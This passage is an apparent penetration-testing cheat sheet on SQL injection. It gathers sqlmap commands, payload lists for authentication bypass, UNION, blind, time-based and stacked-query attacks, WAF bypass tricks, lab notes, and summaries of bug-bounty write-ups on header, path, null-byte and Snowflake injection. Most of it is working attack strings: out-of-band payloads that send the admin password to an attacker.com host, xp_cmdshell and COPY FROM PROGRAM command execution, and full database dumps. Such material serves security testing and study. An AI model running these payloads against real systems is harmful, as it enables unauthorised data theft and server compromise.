#!/usr/bin/env python def preprocess(req): print("Preprocess") print(req)
```

> Source: PayloadAllTheThings

---

## Suffix And Prefix

The `--suffix` and `--prefix` options allow you to specify additional strings that should be appended or prepended to the payloads generated by SQLMap. These options can be useful when the target application requires specific formatting or when you need to bypass certain filters or protections.

```powershell
sqlmap -u "http://example.com/?id=1" -p id --suffix="-- "
```

* `--suffix=SUFFIX`: The `--suffix` option appends a specified string to the end of each payload generated by SQLMap. * `--prefix=PREFIX`: The `--prefix` option prepends a specified string to the beginning of each payload generated by SQLMap.

> Source: PayloadAllTheThings

---

## Load A Request File

A request file in SQLmap is a saved HTTP request that SQLmap reads and uses to perform SQL injection testing. This file allows you to provide a complete and custom HTTP request, which SQLmap can use to target more complex applications.

```powershell
sqlmap -r request.txt
```

> Source: PayloadAllTheThings

---

## Proxy Configuration For SQLmap

To run SQLmap with a proxy, you can use the `--proxy` option followed by the proxy URL. SQLmap supports various types of proxies such as HTTP, HTTPS, SOCKS4, and SOCKS5.

```powershell
sqlmap -u "http://www.target.com" --proxy="http://127.0.0.1:8080" sqlmap -u "http://www.target.com/page.php?id=1" --proxy="http://127.0.0.1:8080" --proxy-cred="user:pass"
```

* HTTP Proxy:

```ps1
--proxy="http://[username]:[password]@[proxy_ip]:[proxy_port]" --proxy="http://user:pass@127.0.0.1:8080"
```

* SOCKS Proxy:

```ps1
--proxy="socks4://[username]:[password]@[proxy_ip]:[proxy_port]" --proxy="socks4://user:pass@127.0.0.1:1080"
```

* SOCKS5 Proxy:

```ps1
--proxy="socks5://[username]:[password]@[proxy_ip]:[proxy_port]" --proxy="socks5://user:pass@127.0.0.1:1080"
```

> Source: PayloadAllTheThings

---

## Reduce Requests Number

The parameter `--test-filter` is helpful when you want to focus on specific types of SQL injection techniques or payloads. Instead of testing the full range of payloads that SQLMap has, you can limit it to those that match a certain pattern, making the process more efficient, especially on large or slow web applications.

```ps1
sqlmap -u "https://www.target.com/page.php?category=demo" -p category --test-filter="Generic UNION query (NULL)" sqlmap -u "https://www.target.com/page.php?category=demo" --test-filter="boolean"
```

By default, SQLmap runs with level 1 and risk 1, which generates fewer requests. Increasing these values without a purpose may lead to a larger number of tests that are time-consuming and unnecessary.

```ps1
sqlmap -u "https://www.target.com/page.php?id=1" --level=1 --risk=1
```

Use the `--technique` option to specify the types of SQL injection techniques to test for, rather than testing all possible ones.

```ps1
sqlmap -u "https://www.target.com/page.php?id=1" --technique=B
```

> Source: PayloadAllTheThings

---

## SQLmap Without SQL Injection

Using SQLmap without exploiting SQL injection vulnerabilities can still be useful for various legitimate purposes, particularly in security assessments, database management, and application testing. You can use SQLmap to access a database via its port instead of a URL.

```ps1
sqlmap -d "mysql://user:pass@ip/database" --dump-all
```

> Source: PayloadAllTheThings

---

## Second Order Injection

A second-order SQL injection occurs when malicious SQL code injected into an application is not executed immediately but is instead stored in the database and later used in another SQL query.

```powershell
sqlmap -r /tmp/r.txt --dbms MySQL --second-order "http://targetapp/wishlist" -v 3 sqlmap -r 1.txt -dbms MySQL -second-order "http://<IP/domain>/joomla/administrator/index.php" -D "joomla" -dbs
```

> Source: PayloadAllTheThings

---

## Cookie-driven blind SQLi: the payload must end on an UNCLOSED quote because the app appends the closing one

METHOD: When the injection point sits inside a quoted string and the app builds the query by concatenating the raw cookie value, the payload must leave the final quote UNCLOSED. Do not balance it yourself. OBSERVED, TrackingId cookie, boolean oracle = presence of the "Welcome back" message: <tid>' AND '1'='1 -> 200, Welcome back present <tid>' AND '1'='1' -> 200, Welcome back ABSENT <-- trailing quote breaks it <tid>' AND 'ab'='ab' -> absent <tid>' OR 'ab'='ab -> present <tid>' AND 'ab'='ab'-- -> absent (trailing comment marker does not rescue it) The app appends its own closing quote after the cookie value, so the correct payload ends mid-string and the app's quote terminates it. Adding my own terminating quote produces a doubled quote that no longer parses. WHY THIS MATTERS: an over-quoted payload returns a clean HTTP 200 with a perfectly normal page. There is no error, no 500, nothing to distinguish it from a genuinely false condition. Every character-equality test in a batch can return false while the oracle is completely healthy. PROVENANCE CAVEAT, stated plainly: this lab was NOT solved. Length was confirmed as exactly 20 characters and the oracle was verified live, but the …

---

## On Oracle use user_tables not all_tables — all_tables returns ~75 DR$/KU$/HS$_ dictionary rows that bury the t

METHOD: Prefer the schema-scoped catalog view. On Oracle, all_tables is viewable by any user and therefore returns every table the instance owner has, which on a lab instance is dominated by Oracle's own dictionary objects. OBSERVED: SELECT table_name FROM all_tables -> 75 rows, mostly DR$*, KU$*, HS$_*, and other internal dictionary objects SELECT table_name FROM user_tables -> 2 rows, the real application tables The two real tables were not even visible in the 75-row listing without filtering, so this is not just noise — it is a listing that hides its own answer. CROSS-ENGINE PARALLEL, same lab series, different engine: SELECT table_name FROM information_schema.tables -> ~179 rows of pg_catalog and information_schema noise on PostgreSQL ... WHERE table_schema='public' -> the 2 real tables So the rule generalises to one sentence: scope the catalog query to the current schema. Oracle spells it user_tables, PostgreSQL needs table_schema='public'. MSSQL would be sys.tables scoped to the current DB. SECOND POINT, identifier case. Oracle folds unquoted identifiers to UPPERCASE. Querying WHERE table_name='users_alvvnz' in lowercase returns zero rows and looks like "the table does not …

---

## SQL Injection — Union-based — Overview

Attacker uses UNION to retrieve data from other DB tables. Requires column count and compatible data types.

---

## SQL Injection — Union-based — Tools

- sqlmap
- burpsuite
- curl
- ffuf

---

## SQL Injection — Blind Boolean-based — Overview

No data returned. Infer data by observing true/false application responses.

---

## SQL Injection — Blind Boolean-based — Tools

- sqlmap
- burpsuite intruder
- python3

---

## Description

SQL Injection (SQLi) allows an attacker to interfere with database queries, enabling unauthorized data access, data manipulation, authentication bypass, and in some cases full server compromise.

---

## Detection / Recon

Inject special characters and observe errors or behavioral differences:

```
'  "  `  ;  )  *
%27  %22  %23  %3B  %29  %2A
%%2727  %25%27
```

Logic testing (tautologies):
```sql
page.asp?id=1 or 1=1 --       -- true
page.asp?id=1' or 1=1 --      -- true
page.asp?id=1" or 1=1 --      -- true
page.asp?id=1 and 1=2 --      -- false (different response = SQLi)
```

Timing-based detection:
```sql
1' + sleep(10)               -- MySQL
1' || pg_sleep(10)           -- PostgreSQL
1' WAITFOR DELAY '0:0:10'    -- MSSQL
1' AND 123=DBMS_PIPE.RECEIVE_MESSAGE('ASD',10)  -- Oracle
```

---

## Detection / Recon — DBMS Identification (keyword-based)

| DBMS       | Payload                                           |
|------------|---------------------------------------------------|
| MySQL      | `conv('a',16,2)=conv('a',16,2)`                  |
| MySQL      | `crc32('MySQL')=crc32('MySQL')`                  |
| MSSQL      | `BINARY_CHECKSUM(123)=BINARY_CHECKSUM(123)`      |
| MSSQL      | `@@CONNECTIONS>0`                                |
| Oracle     | `ROWNUM=ROWNUM`                                  |
| Oracle     | `RAWTOHEX('AB')=RAWTOHEX('AB')`                  |
| PostgreSQL | `5::int=5`                                       |
| PostgreSQL | `current_database()=current_database()`          |
| SQLite     | `sqlite_version()=sqlite_version()`              |
| MSAccess   | `val(cvar(1))=1`                                 |

---

## Detection / Recon — DBMS Identification (error-based)

| DBMS       | Error Message                                                     | Payload |
|------------|-------------------------------------------------------------------|---------|
| MySQL      | `You have an error in your SQL syntax ... near ''`               | `'`     |
| PostgreSQL | `ERROR: unterminated quoted string at or near "'"`               | `'`     |
| MSSQL      | `Unclosed quotation mark after the character string ''.`         | `'`     |
| Oracle     | `ORA-00933: SQL command not properly ended`                      | `'`     |

---

## Detection / Recon — Comments by DBMS

```sql
-- MySQL:       # comment   -- comment   /*comment*/   /*! MYSQL Special */
-- PostgreSQL:  --comment   /*comment*/
-- MSSQL:       --comment   /*comment*/
-- Oracle:      --comment
-- SQLite:      --comment   /*comment*/
```

---

## Payloads — Basic Authentication Bypass

```sql
' OR '1'='1
' OR '1'='1'--
' OR 1=1--
' or 1=1 limit 1 --
admin'--
' OR 1=1#
```

GBK encoding bypass (when `'` is escaped):
```sql
%A8%27 OR 1=1;-- 2
%bf' or 1=1 -- --
```

---

## Payloads — UNION Based

Determine column count:
```sql
1' ORDER BY 1--+   -- true
1' ORDER BY 2--+   -- true
1' ORDER BY 4--+   -- false → 3 columns
1' UNION SELECT null--
1' UNION SELECT null,null--
1' UNION SELECT null,null,null--   -- worked
```

Extract schema info:
```sql
-1' UNION SELECT 1,2,gRoUp_cOncaT(0x7c,schema_name,0x7c) FROM information_schema.schemata
-1' UNION SELECT 1,2,3,gRoUp_cOncaT(0x7c,table_name,0x7C) FROM information_schema.tables WHERE table_schema=database()
-1' UNION SELECT 1,2,3,gRoUp_cOncaT(0x7c,column_name,0x7C) FROM information_schema.columns WHERE table_name='users'
1' UNION SELECT username, password FROM users --
```

---

## Payloads — Error Based

```sql
-- PostgreSQL:
LIMIT CAST((SELECT version()) as numeric)
-- MySQL:
(select 1 and row(1,1)>(select count(*),concat(CONCAT(@@VERSION),0x3a,floor(rand()*2))x from (select 1 union select 2)a group by x limit 1))
-- Generic error blind (SQLite):
' AND CASE WHEN 1=1 THEN 1 ELSE json('') END AND 'A'='A   -- OK
' AND CASE WHEN 1=2 THEN 1 ELSE json('') END AND 'A'='A   -- error
```

---

## Payloads — Blind Boolean Based

```sql
http://example.com/item?id=1 AND 1=1 --   -- normal response
http://example.com/item?id=1 AND 1=2 --   -- different response
http://example.com/item?id=1 AND LENGTH(@@hostname)=N --
http://example.com/item?id=1 AND ASCII(SUBSTRING(@@hostname,1,1))=104 --
?id=1 AND SELECT SUBSTR(table_name,1,1) FROM information_schema.tables = 'A'
```

---

## Payloads — Time Based

```sql
' AND SLEEP(5)/*
' AND '1'='1' AND SLEEP(5)
' ; WAITFOR DELAY '00:00:05' --
BENCHMARK(2000000,MD5(NOW()))
1 and (select sleep(10) from users where SUBSTR(table_name,1,1) = 'A')#
```

---

## Payloads — Out of Band (DNS Exfiltration)

```sql
-- MySQL:
LOAD_FILE('\\\\BURP-COLLABORATOR.oastify.com\\a')
SELECT ... INTO OUTFILE '\\\\BURP-COLLABORATOR.oastify.com\a'
-- MSSQL:
exec master..xp_dirtree '//BURP-COLLABORATOR.oastify.com/a'
-- Oracle (via XXE):
a' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='admin')||'.attacker.com/">%remote;]>'),'/l') FROM dual-- -
-- DNS file read:
select load_file(concat('\\\\',version(),'.attacker.site\\a.txt'));
```

---

## Payloads — Stacked Queries

```sql
1; EXEC xp_cmdshell('whoami') --
name=','');WAITFOR%20DELAY%20'0:0:5'--%20-
```

---

## Payloads — Routed Injection

```sql
' union select 0x2720756e696f6e2073656c65637420312c3223#
-- hex of: ' union select 1,2#
-1' union select 0x2d312720756e696f6e2073656c656374206c6f67696e2c70617373776f72642066726f6d2075736572732d2d2061 -- a
```

---

## Payloads — Raw Hash Auth Bypass (PHP md5 raw)

```
ffifdyop      → md5 raw produces 'or'... → bypasses: SELECT * FROM admin WHERE pass=''.md5($pw,true).''
```
Injected hash bypass:
```sql
admin' AND 1=0 UNION ALL SELECT 'admin', '161ebd7d45089b3446ee4e0d86dbcf92'--
-- 161ebd7d45089b3446ee4e0d86dbcf92 = MD5("P@ssw0rd")
```

---

## Payloads — INSERT Statement Attacks

```sql
-- ON DUPLICATE KEY UPDATE password reset:
INSERT INTO users (email,password) VALUES ("legit@x.com","hash"),("admin@x.com","hash") ON DUPLICATE KEY UPDATE password="hash" -- ";
-- SQL Truncation: register username "admin[25 spaces]a" to overwrite admin's password
-- Extract via 2 accounts:
username=TEST&password=TEST&email=TEST'),('other','pass',(select flag from flag limit 1))-- -
```

---

## Payloads — PDO Prepared Statement Bypass (PHP)

Detect: `GET /index.php?col=%3f%23%00&name=anything`
Exploit: `GET /index.php?col=\%3f%23%00&name=x%60+FROM+(SELECT+table_name+AS+%60'x%60+from+information_schema.tables)y%3b%2523`

---

## Payloads — Structured Query-Builder Injection (HoneySQL/AST)

```json
POST /api/session/reset_password
{ "token": "<token>", "user-id": {"raw": "<SQL expression>"}, "password": "newpass" }
```

---

## Bypass Techniques — No Space

```sql
?id=1%09and%091=1%09--     -- tab
?id=1%0Aand%0A1=1%0A--     -- newline
?id=1%0Dand%0D1=1%0D--     -- CR
?id=1%A0and%A01=1%A0--     -- non-breaking space
?id=1/*comment*/and/**/1=1/**/--
?id=(1)and(1)=(1)--
?id=1/*!12345UNION*//*!12345SELECT*/1--
```

---

## Bypass Techniques — No Comma

```sql
LIMIT 0,1          → LIMIT 1 OFFSET 0
SUBSTR('SQL',1,1)  → SUBSTR('SQL' FROM 1 FOR 1)
SELECT 1,2,3       → UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c
```

---

## Bypass Techniques — No Equal

```sql
SUBSTRING(VERSION(),1,1) LIKE (5)
SUBSTRING(VERSION(),1,1) NOT IN (4,3)
SUBSTRING(VERSION(),1,1) BETWEEN 3 AND 4
```

---

## Bypass Techniques — Case / Operator Substitution

```
AND → &&   OR → ||   = → LIKE/REGEXP/RLIKE   > → NOT BETWEEN 0 AND X   WHERE → HAVING
```

---

## Bypass Techniques — Bypass Column Name Restriction

```sql
-- Access 3rd column without knowing its name:
SELECT F.3 FROM (SELECT 1,2,3 UNION SELECT * FROM demo)F;
-1 UNION SELECT 0,0,0,F.3 FROM (SELECT 1,2,3 UNION SELECT * FROM demo)F;
```

---

## Bypass Techniques — ORDER BY Identifier Injection

Prepared statements cannot bind identifiers. If `sort` parameter is reflected as `ORDER BY \`$sort\``, inject:
```sql
sort=`col`,sleep(5)--
```

---

## Tools

- **sqlmap** — automatic detection and exploitation
  ```bash
  sqlmap -u "http://target.com/page?id=1" --dbs
  sqlmap -u "http://target.com/page?id=1" -D dbname --tables
  sqlmap -u "http://target.com/page?id=1" --level=5 --risk=3 --tamper=space2comment
  sqlmap -r request.txt --batch --dump
  ```
- **ghauri** — advanced cross-platform SQLi tool
- **Atlas** — WAF bypass suggestion tool

---

## Custom HTTP headers are an injection surface too - here the User header carried the payload

An API sent `User: user.abc` on every request as the logged-in username. Changing the value failed with a 500 "cannot get this API access", but `' OR 1=1- -` in the same header returned valid data - SQLi in a value the developers never treated as input. The request then worked with the `Authorization` header removed, so the injection bypassed authentication as well. Fuzz every non-standard header the target adds (`User`, `X-User`, `X-Username`, `X-Account`, `X-Tenant`, `Referer`, `X-Forwarded-For`) and hand them to sqlmap with `-H 'User: *'`; WAFs and input filters are usually configured for the body and URL only.

> Source: https://medium.com/@yoshimlutfi/sql-injection-in-the-http-custom-header-fd117ba1435e

---

## Multi-line SQL and the -- - comment: switch to /* */ and brute-force the column count

A Laravel `GET /event/detail/52'` exploded into a debug page that printed the query: `select a.*, ee.status from tb_karya a join entered_event ee on ee.id = a.event_id where a.id = '$id' and ee.status = 1` - spread over several lines. `ORDER BY` up to 99999999 produced no error at all, so the column count had to be brute-forced (32 columns). The first `UNION SELECT ... -- -` failed with "Unknown table ee" because `-- -` comments only to end-of-line, leaving the `and ee.status = 1` on the next line active; a block comment closed the whole rest of the statement. When ORDER BY is silent or the injected fragment spans multiple lines, comment with `/*` and binary-search the UNION column list.

> Source: https://medium.com/@robyfirnandoyusuf/sql-injection-union-based-unknown-table-x-multi-line-query-issue-b70ab3a5c68c

---

## Blind boolean SQLi hiding in a URL path segment

Some applications have no query parameter at all - the id sits in the path and the backend pulls the digits out of it with a regex, e.g. `https://target.tld/resume/anything-76541`. That is still a SQL sink, and it is invisible to the usual parameter scanners. Test it with a quote first (`/resume/anything-76541'` gives a 404 with a JS redirect), then with a boolean: `/resume/anything-76541'%20OR%20'` returns the resume again, i.e. the condition is true, and the id is quoted in the query (`WHERE userID='76541'`). The arithmetic proof `76541+1-1` returns the same record as `76541`, which confirms injection in the path segment. sqlmap struggles here - it expects a parameter - so hand-craft the true/false pair.

> Source: https://medium.com/@zatikyan.sevada/blind-boolean-based-sqli-by-manipulating-url-96e1e086378c

---

## Null byte injection exposed the query, and PostgreSQL's COPY turned it into RCE

On a Node.js/GraphQL/PostgreSQL stack, appending a null byte to a parameter (`%00` or the literal `\\u0000`) made the application stop binding parameters and fall back to string-built SQL - and the error message showed the whole query (`select * from passwords where password = mypassword`). That visible query tells you exactly which payload shape fits, and on PostgreSQL the escalation to code execution is one statement: `COPY some_table (column) FROM PROGRAM 'id'` runs the command on the server. The general pattern to remember: whenever a stack mixes an ORM with hand-built SQL, try the null byte and other type-juggling separators (`%00`, `\u0000`, `[]`, `{}`, `,`) to see whether the parameter binding can be broken - and on PostgreSQL, remember COPY FROM PROGRAM.

> Source: https://medium.com/@eyaalgabay/how-i-made-easy-information-disclosure-bugs-in-graphql-82284b05d7b4

---

## sqlmap misses a manually-confirmed injection - inspect its actual payload at -v 3 and fix with --prefix/--suffix

When manual time-based blind SQLi is confirmed (e.g. WAITFOR DELAY '0:0:11' in a sortBy parameter returns 11,105ms; '0:0:7' returns 7,125ms; '0:0:4' returns 4,064ms) but sqlmap fails to detect the same parameter, the usual cause is payload SHAPE, not detection logic. Raise verbosity to -v 3 (5 is overwhelming) and read the exact request sqlmap sends: on this MSSQL/.aspx target sqlmap was forming `WAITFOR DELAY'0.0.11'--` without the leading value or trailing space, so the query never parsed. Fix it by supplying the missing framing explicitly: --prefix="1" --suffix="-- " (note the trailing space inside the suffix; spaces must also be encoded properly). Working command shape: sqlmap -u "https://example.com/SearchDocs.aspx?...&sortBy=*&..." --level=3 --technique=T --dbms="Microsoft SQL Server" --prefix="1" --suffix="-- " --batch. General rule: the --prefix/--suffix flags exist precisely for injections that need surrounding syntax (ORDER BY columns, IN-clause members, quoted contexts) - when sqlmap and manual testing disagree, watch what sqlmap actually sends before switching tools.

> Source: https://clarkvoss.medium.com/the-prefix-the-suffix-and-the-sql-injection-that-almost-got-away-b76376cb74e1

---

## Snowflake SQLi extraction via compile-time constant folding - SYSTEM$WAIT forces session-metadata evaluation before execution, turning compilation errors (which apps pass through) into the extraction channel

Confirmed-but-unreadable SQLi against a Snowflake backend (reporting endpoint; a filter_type parameter substituted into a query template). THE WALL: every standard error-based payload (1/(SELECT 0), TO_NUMBER(CURRENT_USER()), CAST(CURRENT_ROLE() AS INT), 1 AND 1=(SELECT 1/0)) compiled, began EXECUTING, failed as intended - and the app's error handler caught every EXECUTION failure and returned HTTP 200 {"data":[]} (the dashboard renders an empty state instead of a stack trace). Uniform failure looked like filtering, but it was a PHASE problem. THE THREE PHASES: (1) parsing - syntactic validity; (2) COMPILATION - resolves identifiers, checks types, folds expressions, builds the execution plan (runs on the cloud-services layer, no warehouse involved); (3) execution - the compiled plan runs against the warehouse (scans, row-value conversions, arithmetic failures, timeouts). Snowflake numbers errors by group: COMPILATION errors = code 0001 (phase 2); EXECUTION errors = code 5001 (phase 3). THE ASYMMETRY (the transferable bug class): the app's handler almost always catches EXECUTION failures, because those happen in normal operation (a bad row, a timeout, a type problem in the data). COMPILATION failures look to the application like a bug in its own SQL template, which is not supposed to happen in production - so they get passed straight back to the caller or written verbatim into the response's error field (revealing table names, join conditions, aliases, and dozens of column names). A handler that filters by phase leaks by phase. THE TECHNIQUE: SYSTEM$WAIT(amount [, time_unit]) pauses a query for a specified time; when its argument is not a literal constant, the compiler attempts to reduce the expression to a constant (CONSTANT FOLDING) - and session functions (CURRENT_DATABASE(), CURRENT_USER(), CURRENT_ROLE()) qualify because their values already exist in the session context, resolvable during compilation without a warehouse. SYSTEM$WAIT(CURRENT_DATABASE()) in a session connected to ANALYTICS_PROD: the compiler effectively reaches SYSTEM$WAIT(TO_NUMBER('ANALYTICS_PROD', 18, 0)); the string cannot become a valid numeric constant, so compilation stops - and the error INCLUDES THE FOLDED VALUE: "argument 0 to function SqlIdentifier{identifierName=SYSTEM$WAIT} needs to be constant, found 'TO_NUMBER('ANALYTICS_PROD', 18, 0)'". The value appears inside the complaint about the value - that is the extraction channel. The payload never reaches normal execution; it forces Snowflake to reason about the argument during compilation, then fails while describing what it found. THE LIMIT: constant folding only works on expressions Snowflake can resolve WITHOUT reading table data - session and connection metadata only (database, user, role, account, region, warehouse); a subquery requires a warehouse (phase 3) and cannot be folded, so no table rows through this channel - still worth having from an injection point that initially appeared confirmed but unreadable. THE META-LESSON: when every payload fails identically, it does not always mean the database has nothing left to say - sometimes the response is only showing you where the application stopped listening. Fix shape: bind the parameters (string substitution into a query template is the actual bug, everything else is downstream); validate request bodies at the entry point (injection points sit on legacy parameter names no client has referenced in years); do not return database errors to clients AT ALL, not the compilation ones either; set a query tag on every query for attribution. Battery: (1) against Snowflake backends with caught error channels, deliberately test COMPILATION failures first: an unmatched single quote should return a verbose SQL compilation error (table names, joins, columns) where execution failures return an empty array - if compilation errors surface, the phase asymmetry exists and is the channel; (2) use SYSTEM$WAIT(<session-function>) as the constant-folding oracle: SYSTEM$WAIT(CURRENT_DATABASE()), SYSTEM$WAIT(CURRENT_USER()), SYSTEM$WAIT(CURRENT_ROLE()), plus CURRENT_ACCOUNT(), CURRENT_REGION(), CURRENT_WAREHOUSE() - each folds to its session value and surfaces inside the needs-to-be-constant error; (3) remember the channel is bounded to session/connection metadata - useful for fingerprinting the backend context (which DB, which role, which warehouse) rather than row data; (4) on other databases, look for the same phase split: any mechanism that forces value evaluation BEFORE execution (type checking, constant folding, identifier resolution) can leak through handlers that only catch runtime errors; (5) probe both error classes separately before concluding a SQLi channel is closed - one deliberate syntax error (compilation) and one deliberate division-by-zero (execution) per injection point.

> Source: https://infosecwriteups.com/snowflake-sql-injection-via-compile-time-constant-folding-with-system-wait-81374a58e089
